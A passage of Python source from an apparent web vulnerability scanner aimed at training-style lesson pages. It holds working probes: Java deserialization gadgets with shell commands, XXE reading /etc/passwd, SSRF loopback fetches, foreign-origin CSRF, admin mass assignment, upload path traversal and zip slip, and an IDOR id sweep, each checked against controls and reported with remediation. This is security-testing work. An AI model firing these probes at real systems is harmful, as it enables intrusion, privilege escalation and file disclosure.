        # Printed UIDs go stale, so small UID variants are tried.
        class_info = parse_java_serializable(page_body) \
            if page_body else None
        if class_info and not already("deserialization") and (
                re.search(r"token|data|object|payload|serialized",
                          param, re.IGNORECASE)
                or "rO0AB" in (page_body or "")):
            delay = delay_seconds(page_body)
            _t0 = time.monotonic()
            g_status, _h, g_body, _u = await send("wrgarbage123")
            g_elapsed = time.monotonic() - _t0
            if success_state(g_body) is not True and g_elapsed < 2:
                for uid in java_uid_candidates(class_info.get("uid")):
                    token = build_java_serialized(
                        class_info, uid, f"sleep {delay}")
                    _t0 = time.monotonic()
                    status, _h, body, _u = await send(token)
                    elapsed = time.monotonic() - _t0
                    flip = success_state(body) is True
                    if not flip and elapsed < delay - 1:
                        continue
                    echo = build_java_serialized(
                        class_info, uid, "echo wrtest")
                    _t0 = time.monotonic()
                    e_status, _h, e_body, _u = await send(echo)
                    e_elapsed = time.monotonic() - _t0
                    if e_elapsed >= delay - 1 or \
                            success_state(e_body) is True:
                        continue
                    if self._assign_dedupe(
                            f"deserialization:{target['base_url']}"):
                        return True
                    self._emit_assignment(
                        target,
                        title=f"Deserialization: {param} @ {path}",
                        severity=Severity.CRITICAL,
                        vuln_type="Insecure Deserialization "
                                  "(assignment gadget-construction "
                                  "proof)",
                        payload=(f"<serialized {class_info['class']} "
                                 f"uid={uid} action=sleep {delay}>"),
                        status=status, body=body,
                        quote=success_quote(body),
                        delta=(f"Garbage control {g_elapsed:.1f}s "
                               f"silent; constructed gadget delayed "
                               f"{elapsed:.1f}s"
                               + (" and success=True" if flip else "")
                               + f"; echo control {e_elapsed:.1f}s "
                               "silent"),
                        controls={**base_controls,
                                  "garbage_status": g_status,
                                  "garbage_elapsed_s":
                                      round(g_elapsed, 2),
                                  "echo_status": e_status,
                                  "echo_elapsed_s":
                                      round(e_elapsed, 2),
                                  "gadget_elapsed_s":
                                      round(elapsed, 2)},
                        cwe="CWE-502",
                        remediation="Never deserialize untrusted "
                                    "input; use signed, typed data "
                                    "formats instead.",
                        owasp="A08:2021 Software and Data "
                              "Integrity Failures")
                    return True

        # --- SSRF: url-shaped parameter, loopback fetch on own port.
        if is_url_param(param):
            if already("ssrf"):
                return True
            c_status, _h, c_body, _u = await send(
                "http://127.0.0.1:1/wr-nonexistent123")
            if success_state(c_body) is not True:
                for payload in ssrf_loopback_payloads(
                        target["base_url"],
                        target.get("page_url", "")):
                    status, _h, body, _u = await send(payload)
                    if success_state(body) is True:
                        if self._assign_dedupe(
                                f"ssrf:{target['base_url']}"):
                            return True
                        self._emit_assignment(
                            target,
                            title=f"SSRF: {param} @ {path}",
                            severity=Severity.HIGH,
                            vuln_type="SSRF (assignment loopback-"
                                      "fetch proof)",
                            payload=payload, status=status, body=body,
                            quote=success_quote(body),
                            delta=("Benign and closed-port loopback "
                                   "controls silent; server fetched "
                                   f"internal {payload} "
                                   "success=True"),
                            controls={**base_controls,
                                      "closed_port_status": c_status,
                                      "closed_port_success":
                                          success_state(c_body)},
                            cwe="CWE-918",
                            remediation="Allowlist fetch destinations; "
                                        "reject loopback/private "
                                        "addresses after DNS "
                                        "resolution.",
                            owasp="A10:2021 SSRF")
                        return True

                # Whitelisted fetch forms reject loopback but fetch
                # a sibling resource / page-named URL server-side.
                siblings = ssrf_sibling_candidates(original, page_body)
                page_urls = ssrf_page_urls(page_body,
                                           target["base_url"])
                if siblings or page_urls:
                    nonexistent = (
                        re.sub(r"[^/]+$", "wr-nonexistent123.png",
                               siblings[0]) if siblings else
                        "http://127.0.0.1:1/wr-nonexistent123")
                    n_status, _h, n_body, _u = await send(nonexistent)
                    if success_state(n_body) is not True:
                        for payload in siblings + page_urls:
                            status, _h, body, _u = await send(payload)
                            if success_state(body) is not True:
                                continue
                            if self._assign_dedupe(
                                    f"ssrf:{target['base_url']}"):
                                return True
                            kind = ("sibling-resource"
                                    if payload in siblings
                                    else "page-named-url")
                            self._emit_assignment(
                                target,
                                title=f"SSRF: {param} @ {path}",
                                severity=Severity.HIGH,
                                vuln_type=f"SSRF (assignment {kind} "
                                          "fetch proof)",
                                payload=payload, status=status,
                                body=body, quote=success_quote(body),
                                delta=("Benign, closed-port and "
                                       "nonexistent-resource controls "
                                       "silent; server fetched "
                                       f"attacker-chosen {payload} "
                                       "success=True"),
                                controls={**base_controls,
                                          "closed_port_status":
                                              c_status,
                                          "closed_port_success":
                                              success_state(c_body),
                                          "nonexistent_status":
                                              n_status,
                                          "nonexistent_success":
                                              success_state(n_body)},
                                cwe="CWE-918",
                                remediation="Allowlist fetch "
                                            "destinations; reject "
                                            "loopback/private "
                                            "addresses after DNS "
                                            "resolution.",
                                owasp="A10:2021 SSRF")
                            return True

        # --- CSRF: state-changing form, foreign Origin, no token.
        has_token = any(h in k.lower() for k in all_params
                        for h in self._CSRF_FIELD_HINTS)
        state_change = bool(re.search(
            r"/(?:confirm|flag|transfer|payment|delete|update|"
            r"review|feedback|subscribe|vote)(?:[/_-]|$)", path,
            re.IGNORECASE)) or param.lower() in ("confirm", "flag") \
            or param.lower().startswith("confirm")
        if state_change and not has_token:
            if already("csrf"):
                return True
            foreign = {"Origin": "https://foreign.example",
                       "Referer": "https://foreign.example/attack"}
            plausible = original or (
                "true" if param.lower() in ("confirm", "flag")
                else "wrforeign123")
            g_status, _h, g_body, _u = await send(
                "wrgarbage123", headers=foreign)
            if success_state(g_body) is not True:
                status, _h, body, _u = await send(
                    plausible, headers=foreign)
                if success_state(body) is True:
                    if self._assign_dedupe(
                            f"csrf:{target['base_url']}"):
                        return True
                    self._emit_assignment(
                        target,
                        title=f"CSRF: {param} @ {path}",
                        severity=Severity.HIGH,
                        vuln_type="CSRF (assignment foreign-origin "
                                  "proof)",
                        payload=f"{param}={plausible} "
                                f"(foreign Origin, no token)",
                        status=status, body=body,
                        quote=success_quote(body),
                        delta=("Same-origin benign and foreign-origin "
                               "garbage controls silent; foreign-"
                               "origin submission without any token "
                               "success=True"),
                        controls={**base_controls,
                                  "foreign_garbage_status": g_status,
                                  "foreign_garbage_success":
                                      success_state(g_body)},
                        cwe="CWE-352",
                        remediation="Require an unpredictable CSRF "
                                    "token and verify Origin/Referer "
                                    "on state-changing requests.",
                        owasp="A01:2021 Broken Access Control")
                    return True
        return False

    async def _assignment_xxe_group(self, session, group, proxy,
                                    page_body) -> None:
        """XXE via XML content-type switch on a catalog page form.

        Gated by the content page teaching XML plus a text/comment-
        shaped POST form. External-entity file signature is the
        strong proof; internal-entity canary expansion counts only
        with an oracle flip and silent benign/undefined controls
        (a hardened parser may expand internal entities safely).
        """
        from ..assignment_proof import (page_forms, success_quote,
                                       success_state, xxe_bodies,
                                       xxe_external_body)

        if not group or not page_body \
                or not re.search(r"\bxml\b", page_body, re.IGNORECASE):
            return
        page_url = group[0].get("page_url") or ""
        forms = [(m, a, f) for m, a, f in page_forms(page_body, page_url)
                 if m == "POST" and (
                     any(re.search(r"text|comment|message|content|"
                                   r"body|xml", x, re.IGNORECASE)
                         for x in f)
                     or re.search(r"comment|xml|xxe",
                                  urlparse(a).path,
                                  re.IGNORECASE))]
        for _method, action, fields in forms[:3]:
            if f"xxe:{action}" in getattr(self, "_assign_emitted",
                                          set()):
                continue
            field = next((f for f in fields
                          if re.search(r"text|comment|message|"
                                       r"content|body|xml", f,
                                       re.IGNORECASE)), "text")
            canary = f"wrxxe{secrets.token_hex(5)}"
            benign_body, entity_body, control_body = xxe_bodies(
                field, canary)

            async def post_xml(body_text):
                # Wave42: one transient 5xx/transport error (lost
                # lesson context under load) used to abandon the
                # whole form -- and, via the lane's catch, every
                # later group probe. Re-prime and retry once.
                for attempt in range(2):
                    try:
                        self._requests_sent = getattr(
                            self, "_requests_sent", 0) + 1
                        async with session.post(
                                action, data=body_text.encode(),
                                headers={
                                    "Content-Type": "application/xml"},
                                proxy=proxy,
                                allow_redirects=True) as resp:
                            status = resp.status
                            body = await resp.text(errors="ignore")
                    except (aiohttp.ClientError,
                            asyncio.TimeoutError):
                        status, body = 0, ""
                    if status and status < 500:
                        return status, body
                    if attempt == 0:
                        await self._prime_page(
                            session, {"page_url": page_url}, proxy)
                return status, body

            b_status, b_body = await post_xml(benign_body)
            # External entity file read. Live lesson endpoints flip
            # the oracle without echoing file content (output null),
            # so proof is flip + benign silent + nonexistent-file
            # silent; a passwd signature, when echoed, is the quote.
            status, body = await post_xml(xxe_external_body(
                field, "file:///etc/passwd"))
            if success_state(body) is True \
                    and success_state(b_body) is not True \
                    and "root:x:0:0:" not in b_body:
                c_status, c_body = await post_xml(xxe_external_body(
                    field, "file:///etc/wr-nonexistent123"))
                if "root:x:0:0:" not in c_body \
                        and success_state(c_body) is not True:
                    if self._assign_dedupe(f"xxe:{action}"):
                        continue
                    self._emit_assignment(
                        {"base_url": action, "param": field,
                         "method": "POST", "page_url": page_url,
                         "all_params": {}, "original": "",
                         "content_type": "xml"},
                        title=f"XXE: {field} @ "
                              f"{urlparse(action).path}",
                        severity=Severity.CRITICAL,
                        vuln_type="XXE (assignment external-entity "
                                  "proof)",
                        payload="<!ENTITY wrxxe SYSTEM "
                                "\"file:///etc/passwd\">",
                        status=status, body=body,
                        quote=("root:x:0:0:"
                               if "root:x:0:0:" in body
                               else success_quote(body)),
                        delta=("XML external entity (file:///etc/"
                               "passwd) flipped success=True"
                               + (" with passwd signature"
                                  if "root:x:0:0:" in body else "")
                               + "; benign XML and nonexistent-file "
                               "controls silent"),
                        controls={"benign_status": b_status,
                                  "benign_success":
                                      success_state(b_body),
                                  "nonexistent_status": c_status,
                                  "nonexistent_success":
                                      success_state(c_body)},
                        cwe="CWE-611",
                        remediation="Disable DTD/external entities "
                                    "in the XML parser.",
                        owasp="A05:2021 Security Misconfiguration")
                    continue
            # Internal-entity canary + flip + silent controls.
            if success_state(b_body) is True or canary in b_body:
                continue
            status, body = await post_xml(entity_body)
            if canary not in body or success_state(body) is not True:
                continue
            c_status, c_body = await post_xml(control_body)
            if canary in c_body or success_state(c_body) is True:
                continue
            if self._assign_dedupe(f"xxe:{action}"):
                continue
            self._emit_assignment(
                {"base_url": action, "param": field,
                 "method": "POST", "page_url": page_url,
                 "all_params": {}, "original": "",
                 "content_type": "xml"},
                title=f"XXE: {field} @ {urlparse(action).path}",
                severity=Severity.CRITICAL,
                vuln_type="XXE (assignment entity-expansion proof)",
                payload=f'<!ENTITY wrxxe "{canary}">',
                status=status, body=body, quote=canary,
                delta=("Internal entity canary expanded and "
                       "success=True; benign XML and undefined-"
                       "entity controls silent"),
                controls={"benign_status": b_status,
                          "benign_success": success_state(b_body),
                          "undefined_status": c_status,
                          "undefined_success": success_state(c_body)},
                cwe="CWE-611",
                remediation="Disable DTD processing in the XML "
                            "parser (disallow DOCTYPE).",
                owasp="A05:2021 Security Misconfiguration")

    async def _assignment_mass_assign(self, session, url, proxy,
                                      page_url) -> bool:
        """User-creation mass-assignment on a hidden collection.

        A non-admin session POSTs JSON user creations to a hidden
        user-collection endpoint: benign (no flag), garbage-flag
        and explicit-false controls must echo a non-admin record
        (or reject), while ``admin: true`` echoing ``admin: true``
        for our canary username proves the privilege flag is
        mass-assigned. Returns True when proven.
        """
        from ..assignment_proof import (parse_json_body,
                                       user_creation_admin)

        if f"massassign:{url}" in getattr(self, "_assign_emitted",
                                           set()):
            return True

        async def create(payload):
            self._requests_sent = getattr(
                self, "_requests_sent", 0) + 1
            try:
                async with session.post(
                        url, json=payload, proxy=proxy,
                        allow_redirects=True) as resp:
                    return resp.status, await resp.text(
                        errors="ignore")
            except (aiohttp.ClientError, asyncio.TimeoutError):
                return 0, ""

        def canary():
            return f"wrprobe{secrets.token_hex(4)}"

        benign_user = canary()
        b_status, b_body = await create(
            {"username": benign_user, "password": "WrProbe1234"})
        benign = parse_json_body(b_body) or {}
        if not (200 <= b_status < 300
                and benign.get("username") == benign_user
                and benign.get("admin") is not True):
            return False
        garbage_user = canary()
        g_status, g_body = await create(
            {"username": garbage_user, "password": "WrProbe1234",
             "admin": "wrgarbage123"})
        if user_creation_admin(g_body, garbage_user) is True:
            return False
        false_user = canary()
        f_status, f_body = await create(
            {"username": false_user, "password": "WrProbe1234",
             "admin": False})
        if user_creation_admin(f_body, false_user) is True:
            return False
        exploit_user = canary()
        status, body = await create(
            {"username": exploit_user, "password": "WrProbe1234",
             "admin": True})
        if user_creation_admin(body, exploit_user) is not True:
            return False
        quote_m = re.search(r'"admin"\s*:\s*true', body)
        if not quote_m:
            return False
        if self._assign_dedupe(f"massassign:{url}"):
            return True
        path = urlparse(url).path
        self._emit_assignment(
            {"base_url": url, "param": "admin", "method": "POST",
             "page_url": page_url, "all_params": {},
             "original": "", "content_type": "json"},
            title=f"Missing Function-Level Access Control: {path}",
            severity=Severity.CRITICAL,
            vuln_type="Missing Function-Level Access Control "
                      "(assignment user-creation mass-assignment "
                      "proof)",
            payload='{"username": "<canary>", "admin": true}',
            status=status, body=body, quote=quote_m.group(0),
            delta=("Non-admin session created users on the hidden "
                   "collection; benign/garbage/false-flag controls "
                   "echoed non-admin or rejected, admin:true "
                   "echoed admin:true for the canary username"),
            controls={"benign_status": b_status,
                      "benign_admin": benign.get("admin"),
                      "garbage_status": g_status,
                      "false_status": f_status,
                      "false_admin": user_creation_admin(
                          f_body, false_user)},
            cwe="CWE-915",
            remediation="Enforce role authorization on user "
                        "creation and allowlist bindable fields; "
                        "never mass-assign privilege flags.",
            owasp="A01:2021 Broken Access Control")
        return True

    async def _assignment_admin_group(self, session, group, proxy,
                                      page_body, own_cookie="") -> None:
        """Missing function-level access: hidden admin link honoured.

        The page hides an admin-ish link from this session, yet the
        server serves it (oracle flip or a user-record list), while
        an unauthenticated request and a nonexistent sibling path
        stay silent -- authorization is enforced by obscurity only.
        Hidden user collections also get a JSON user-creation
        mass-assignment differential (the list view may 500 while
        creation is honoured).
        """
        from ..assignment_proof import (admin_link_candidates,
                                       identity_fields,
                                       is_user_collection_url,
                                       success_quote, success_state)

        if not group or not page_body:
            return
        page_url = group[0].get("page_url") or ""
        for url in admin_link_candidates(page_body, page_url):
            if is_user_collection_url(url) and \
                    await self._assignment_mass_assign(
                        session, url, proxy, page_url):
                continue
            if f"admin:{url}" in getattr(self, "_assign_emitted",
                                         set()):
                continue

            async def get(target_url, cookie=None):
                self._requests_sent = getattr(
                    self, "_requests_sent", 0) + 1
                headers = {"Cookie": cookie} if cookie else None
                try:
                    async with session.get(
                            target_url, proxy=proxy, headers=headers,
                            allow_redirects=True) as resp:
                        return resp.status, await resp.text(
                            errors="ignore")
                except (aiohttp.ClientError, asyncio.TimeoutError):
                    return 0, ""

            def privileged(body):
                if success_state(body) is True:
                    return True
                ids = re.findall(r'"(?:userId|user_id|id)"\s*:',
                                 body or "")
                return len(ids) >= 2 and bool(identity_fields(body))

            status, body = await get(url)
            if not privileged(body):
                continue
            u_status, u_body = await get(url, cookie="wr_unauth=1")
            if privileged(u_body):
                continue
            sibling = url.rstrip("/") + "-wr-nonexistent123"
            c_status, c_body = await get(sibling)
            if privileged(c_body):
                continue
            if self._assign_dedupe(f"admin:{url}"):
                continue
            path = urlparse(url).path
            self._emit_assignment(
                {"base_url": url,
                 "param": path.rstrip("/").rsplit("/", 1)[-1],
                 "method": "GET", "page_url": page_url,
                 "all_params": {}, "original": "",
                 "content_type": "query"},
                title=f"Missing Function-Level Access Control: "
                      f"{path}",
                severity=Severity.HIGH,
                vuln_type="Missing Function-Level Access Control "
                          "(assignment hidden-link proof)",
                payload="<hidden admin link, own session>",
                status=status, body=body,
                quote=success_quote(body),
                delta=("Page hides this admin link from the "
                       "session, yet the server honoured it "
                       "(success/record list); unauthenticated and "
                       "nonexistent-sibling controls silent"),
                controls={"unauth_status": u_status,
                          "unauth_success": success_state(u_body),
                          "sibling_status": c_status,
                          "sibling_success": success_state(c_body)},
                cwe="CWE-862",
                remediation="Enforce role authorization server-side "
                            "on every administrative function; "
                            "hiding links is not access control.",
                owasp="A01:2021 Broken Access Control")

    async def _assignment_upload_group(self, session, group, proxy,
                                       page_body) -> None:
        """Upload path traversal / zip-slip on a catalog page.

        File forms are invisible to per-target differentials (the
        file field carries no fuzzable value), so multipart shapes
        are probed here: traversal in a text field the server uses
        as a path component, traversal in the uploaded filename,
        and archive entries traversing on extraction. The file
        part name is differential-tested (input name vs id, pages
        rename via JS); benign upload must stay silent and a
        traversal variant must flip the oracle.
        """
        from ..assignment_proof import (multipart_forms, success_quote,
                                       success_state,
                                       traversal_name_variants,
                                       zip_bytes, zip_slip_entries)

        if not group or not page_body:
            return
        page_url = group[0].get("page_url") or ""
        png = bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010806"
            "0000001f15c4890000000a49444154789c6360000000020001e2"
            "21bc330000000049454e44ae426082")
        for form in multipart_forms(page_body, page_url):
            action = form["action"]
            if f"upload-traversal:{action}" in getattr(
                    self, "_assign_emitted", set()):
                continue
            file_field = next(f for f in form["fields"]
                              if f["type"] == "file")
            text_fields = [f for f in form["fields"]
                           if f["type"] in ("text", "hidden")
                           and f["name"] != file_field["name"]]
            # Dual-send text fields under name and id: pages that
            # rename the file part via JS may rename text parts
            # too, and a missing optional field still answers with
            # an oracle, so a benign differential cannot tell.
            base_data = {}
            for f in form["fields"]:
                if f["type"] == "file":
                    continue
                base_data[f["name"]] = f["value"] or "wrtest"
                if f.get("id") and f["id"] != f["name"]:
                    base_data[f["id"]] = f["value"] or "wrtest"
            canary = f"wrprobe{secrets.token_hex(3)}.png"

            async def upload(part_name, data, filename, content,
                             ctype="image/png"):
                # Manual multipart: FormData URL-quotes slashes in
                # filenames, which would hide filename traversal.
                boundary = "wr" + secrets.token_hex(12)
                chunks = []
                for key, value in data.items():
                    chunks.append(
                        f"--{boundary}\r\nContent-Disposition: "
                        f'form-data; name="{key}"\r\n\r\n'
                        f"{value}\r\n".encode())
                safe_name = filename.replace('"', "")
                chunks.append(
                    f"--{boundary}\r\nContent-Disposition: "
                    f'form-data; name="{part_name}"; '
                    f'filename="{safe_name}"\r\n'
                    f"Content-Type: {ctype}\r\n\r\n".encode()
                    + content + b"\r\n")
                chunks.append(f"--{boundary}--\r\n".encode())
                self._requests_sent = getattr(
                    self, "_requests_sent", 0) + 1
                async with session.post(
                        action, data=b"".join(chunks),
                        headers={"Content-Type":
                                 "multipart/form-data; "
                                 f"boundary={boundary}"},
                        proxy=proxy, allow_redirects=True) as resp:
                    return resp.status, await resp.text(
                        errors="ignore")

            # Part-name differential: id first when it differs
            # (JS-renamed), fall back to the input name; the benign
            # upload that answers with an oracle is the control.
            part_names = []
            for candidate in (file_field.get("id"),
                              file_field["name"]):
                if candidate and candidate not in part_names:
                    part_names.append(candidate)
            part_name = b_status = b_body = None
            for candidate in part_names:
                status, body = await upload(
                    candidate, base_data, canary, png)
                if success_state(body) is not None:
                    part_name, b_status, b_body = candidate, status, body
                    break
            if part_name is None or success_state(b_body) is True:
                continue
            controls = {"benign_status": b_status,
                        "benign_success": success_state(b_body),
                        "file_part": part_name}
            variants = []
            for field in text_fields[:2]:
                for value in traversal_name_variants(canary)[:4]:
                    data = {**base_data, field["name"]: value}
                    if field.get("id"):
                        data[field["id"]] = value
                    variants.append((
                        f"{field['name']}={value}", data,
                        canary, png, "image/png"))
            for value in traversal_name_variants(canary)[:3]:
                variants.append((
                    f"filename={value}", base_data, value, png,
                    "image/png"))
            for entry in zip_slip_entries(page_body, canary):
                variants.append((
                    f"zip entry={entry}", base_data, "profile.zip",
                    zip_bytes(entry, png), "application/zip"))
            for label, data, filename, content, ctype in variants:
                status, body = await upload(
                    part_name, data, filename, content, ctype)
                if success_state(body) is not True:
                    continue
                if self._assign_dedupe(
                        f"upload-traversal:{action}"):
                    break
                is_zip = label.startswith("zip entry=")
                self._emit_assignment(
                    {"base_url": action, "param": file_field["name"],
                     "method": "POST", "page_url": page_url,
                     "all_params": base_data, "original": "",
                     "content_type": "multipart"},
                    title=(f"Zip Slip: {file_field['name']} @ "
                           f"{urlparse(action).path}" if is_zip else
                           f"Path Traversal: {file_field['name']} @ "
                           f"{urlparse(action).path}"),
                    severity=Severity.CRITICAL,
                    vuln_type=("Zip Slip (assignment archive-entry "
                               "traversal proof)" if is_zip else
                               "Path Traversal (assignment upload "
                               "proof)"),
                    payload=label, status=status, body=body,
                    quote=success_quote(body),
                    delta=("Benign multipart upload silent; "
                           f"traversal variant {label!r} "
                           "success=True"),
                    controls=controls, cwe="CWE-22",
                    remediation="Resolve uploaded/extracted paths "
                                "against an allowlisted base "
                                "directory; reject traversal in "
                                "names and archive entries.",
                    owasp="A01:2021 Broken Access Control")
                break

    async def _assignment_csrf_flag_group(self, session, group, proxy,
                                          page_body) -> None:
        """Two-step CSRF flag flow on one catalog page.

        Shape: a trigger form whose submission returns a flag value
        in JSON, plus a confirm-flag form on the same page. Both
        submissions carry a foreign Origin and no token; proof is
        garbage-flag control silent, harvested-flag flip. A page
        that requires a real CSRF token never yields the flag to a
        foreign-origin trigger, so secure twins stay silent.
        """
        from ..assignment_proof import (flag_value, page_forms,
                                       success_quote, success_state)

        if not group or not page_body:
            return
        page_url = group[0].get("page_url") or ""
        forms = [(a, f) for m, a, f in page_forms(page_body, page_url)
                 if m == "POST"]
        confirm = next(
            ((a, f) for a, f in forms if any(
                re.search(r"confirm.*flag|flag.*confirm", x,
                          re.IGNORECASE) for x in f)), None)
        if not confirm:
            return
        c_action, c_fields = confirm
        c_field = next(x for x in c_fields if re.search(
            r"confirm.*flag|flag.*confirm", x, re.IGNORECASE))
        if f"csrf-flag:{c_action}" in getattr(
                self, "_assign_emitted", set()):
            return
        triggers = [(a, f) for a, f in forms if a != c_action and (
            any(re.search(r"csrf|flag", x, re.IGNORECASE) for x in f)
            or re.search(r"flag", urlparse(a).path, re.IGNORECASE))]
        if not triggers:
            return
        foreign = {"Origin": "https://foreign.example",
                   "Referer": "https://foreign.example/attack"}

        async def post(action, data):
            self._requests_sent = getattr(
                self, "_requests_sent", 0) + 1
            try:
                async with session.post(
                        action, data=data, headers=foreign,
                        proxy=proxy, allow_redirects=True) as resp:
                    return resp.status, await resp.text(
                        errors="ignore")
            except (aiohttp.ClientError, asyncio.TimeoutError):
                return 0, ""

        # Garbage-flag control first: confirm must stay silent.
        g_status, g_body = await post(
            c_action, {c_field: "wrgarbage123"})
        if success_state(g_body) is True:
            return
        for t_action, t_fields in triggers[:2]:
            data = {f: "true" for f in t_fields
                    if re.search(r"csrf|flag|confirm", f,
                                 re.IGNORECASE)}
            if not data and t_fields:
                data = {t_fields[0]: "true"}
            t_status, t_body = await post(t_action, data)
            flag = flag_value(t_body)
            if not flag or success_state(t_body) is not True:
                continue
            status, body = await post(c_action, {c_field: flag})
            if success_state(body) is not True:
                continue
            if self._assign_dedupe(f"csrf-flag:{c_action}"):
                return
            self._emit_assignment(
                {"base_url": c_action, "param": c_field,
                 "method": "POST", "page_url": page_url,
                 "all_params": {}, "original": "",
                 "content_type": "form"},
                title=f"CSRF: {c_field} @ "
                      f"{urlparse(c_action).path}",
                severity=Severity.HIGH,
                vuln_type="CSRF (assignment flag-flow proof)",
                payload=f"{c_field}=<flag from foreign-origin "
                        f"trigger> (foreign Origin, no token)",
                status=status, body=body,
                quote=success_quote(body),
                delta=("Foreign-origin trigger returned a flag and "
                       "foreign-origin confirm flipped success=True; "
                       "garbage-flag control silent"),
                controls={"garbage_status": g_status,
                          "garbage_success": success_state(g_body),
                          "trigger_status": t_status,
                          "trigger_success": success_state(t_body)},
                cwe="CWE-352",
                remediation="Require an unpredictable CSRF token "
                            "and verify Origin/Referer on "
                            "state-changing requests.",
                owasp="A01:2021 Broken Access Control")
            return

    async def _assignment_hidden_menu_group(self, session, group,
                                            proxy, page_body) -> None:
        """Hidden-menu assignment form answered from page links.

        Shape: POST form with hiddenMenu*/hidden_menu* fields on a
        page carrying admin-ish links. The server flips only when
        the submitted names match the menu items it hides from
        this session -- authorization by obscurity, proven by a
        garbage-names control staying silent.
        """
        from ..assignment_proof import (admin_menu_names, page_forms,
                                       success_quote, success_state)

        if not group or not page_body:
            return
        page_url = group[0].get("page_url") or ""
        names = admin_menu_names(page_body)
        if not names:
            return
        for method, action, fields in page_forms(page_body, page_url):
            menu_fields = [f for f in fields if re.search(
                r"hidden_?menu|menu.*hidden", f, re.IGNORECASE)]
            if method != "POST" or not menu_fields:
                continue
            if f"hidden-menu:{action}" in getattr(
                    self, "_assign_emitted", set()):
                continue

            async def post(data):
                self._requests_sent = getattr(
                    self, "_requests_sent", 0) + 1
                try:
                    async with session.post(
                            action, data=data, proxy=proxy,
                            allow_redirects=True) as resp:
                        return resp.status, await resp.text(
                            errors="ignore")
                except (aiohttp.ClientError,
                        asyncio.TimeoutError):
                    return 0, ""

            g_status, g_body = await post(
                {f: "wrgarbage123" for f in menu_fields})
            if success_state(g_body) is True:
                continue
            # Distinct candidate names per field, link-text order.
            seen, picks = set(), []
            for n in names:
                if n.lower() not in seen:
                    seen.add(n.lower())
                    picks.append(n)
            if len(picks) < len(menu_fields):
                continue
            data = dict(zip(menu_fields, picks))
            status, body = await post(data)
            if success_state(body) is not True:
                continue
            if self._assign_dedupe(f"hidden-menu:{action}"):
                continue
            self._emit_assignment(
                {"base_url": action, "param": menu_fields[0],
                 "method": "POST", "page_url": page_url,
                 "all_params": {}, "original": "",
                 "content_type": "form"},
                title="Missing Function-Level Access Control: "
                      f"{urlparse(action).path}",
                severity=Severity.HIGH,
                vuln_type="Missing Function-Level Access Control "
                          "(assignment hidden-menu proof)",
                payload="<hidden menu names harvested from page "
                        "links>",
                status=status, body=body,
                quote=success_quote(body),
                delta=("Server confirmed the menu items it hides "
                       f"from this session ({', '.join(picks[:len(menu_fields)])}); "
                       "garbage-names control silent"),
                controls={"garbage_status": g_status,
                          "garbage_success": success_state(g_body)},
                cwe="CWE-862",
                remediation="Enforce role authorization server-side "
                            "on every administrative function; "
                            "hiding links is not access control.",
                owasp="A01:2021 Broken Access Control")

    async def _assignment_idor(self, session, target, proxy,
                               group=None, other_cookie="") -> bool:
        """Path-template IDOR: cross-identity canary, then bounded
        sparse-neighbour sweep, against own/far-id controls."""
        from ..assignment_proof import identity_fields, neighbour_ids, \
            success_state

        template = target["base_url"]
        param = target["param"]
        sibling = re.sub(r"/\{[^}/]+\}", "", template)

        async def get(url):
            self._requests_sent = getattr(self, "_requests_sent", 0) + 1
            try:
                async with session.get(url, proxy=proxy,
                                       allow_redirects=True) as resp:
                    return resp.status, await resp.text(errors="ignore")
            except (aiohttp.ClientError, asyncio.TimeoutError):
                return 0, ""

        _st, own_body = await get(sibling)
        own = identity_fields(own_body)
        if not own and group:
            # Own record is empty until the area's own login form is
            # driven. Training/assignment pages routinely disclose
            # the test credentials in the page text ("the id and
            # password ... are 'x' and 'y'"); use only credentials
            # the page itself publishes, never guess.
            login_target = next(
                (t for t in group
                 if "login" in urlparse(t["base_url"]).path.lower()
                 and any("pass" in k.lower()
                         for k in (t.get("all_params") or {}))),
                None)
            page_url = target.get("page_url") or ""
            if login_target is not None and page_url:
                _st, page_body = await get(page_url)
                text = re.sub(r"<[^>]+>", " ", page_body)
                m = re.search(
                    r"(?:id|user(?:name)?|account)[^'\"]{0,60}"
                    r"password[^'\"]{0,40}['\"]([^'\"]{1,40})"
                    r"['\"]\s*(?:and|,|/)\s*['\"]([^'\"]{1,40})"
                    r"['\"]", text, re.IGNORECASE)
                if m:
                    fields = dict(login_target.get("all_params") or {})
                    for key in fields:
                        if "pass" in key.lower():
                            fields[key] = m.group(2)
                        elif "user" in key.lower() or "name" in key.lower():
                            fields[key] = m.group(1)
                    self._requests_sent = getattr(
                        self, "_requests_sent", 0) + 1
                    try:
                        async with session.post(
                                login_target["base_url"], data=fields,
                                proxy=proxy,
                                allow_redirects=True) as resp:
                            await resp.text(errors="ignore")
                    except (aiohttp.ClientError,
                            asyncio.TimeoutError):
                        pass
                    await self._prime_page(session, target, proxy)
                    _st, own_body = await get(sibling)
                    own = identity_fields(own_body)
        own_id = next((str(own[k]) for k in
                       ("userid", "user_id", "id", "accountid",
                        "account_id") if k in own), "")
        # Candidate order: manufactured identity B's own id first
        # (differential canary -- reaching it as A is proof by
        # construction), then a bounded sparse-neighbour sweep.
        canary = (getattr(self, "_idor_canary", {}) or {}).get(
            template) or {}
        candidates: List[Tuple[str, str]] = []
        if canary.get("id") and canary["id"] != own_id:
            candidates.append((canary["id"], "cross_identity_canary"))
        for cand in neighbour_ids(own_id, radius=16):
            if cand not in [c for c, _ in candidates]:
                candidates.append((cand, "neighbour_sweep"))
        for cand in ("1", "2", "3"):
            if cand != own_id and \
                    cand not in [c for c, _ in candidates]:
                candidates.append((cand, "neighbour_sweep"))
        oracle = success_state(own_body) is not None
        for cand, source in candidates[:40]:
            if cand == own_id:
                continue
            url = template.replace("{" + param + "}", cand)
            status, body = await get(url)
            oracle = oracle or success_state(body) is not None
            other = identity_fields(body)
            if not other:
                continue
            other_id = next((str(other[k]) for k in
                             ("userid", "user_id", "id", "accountid",
                              "account_id") if k in other), "")
            differs = bool(other_id and own_id and other_id != own_id) \
                or (own.get("name") and other.get("name")
                    and other["name"] != own["name"])
            if not (differs and (success_state(body) is True
                                 or other_id)):
                continue
            # Negative controls must stay silent: own id through the
            # same template, and a far nonexistent id. An oracle
            # that completes for those too proves nothing.
            controls: Dict[str, Any] = {
                "own_id": own_id, "own_name": own.get("name", ""),
                "candidate_source": source,
                "canary_id": canary.get("id", ""),
                "canary_name": canary.get("name", "")}
            silent = True
            far = str(int(own_id) + 100000) if own_id.isdigit() \
                else "999999999"
            for label, cid in (("own_template", own_id),
                               ("far_id", far)):
                if not cid:
                    continue
                c_status, c_body = await get(
                    template.replace("{" + param + "}", cid))
                c_fields = identity_fields(c_body)
                c_id = next((str(c_fields[k]) for k in
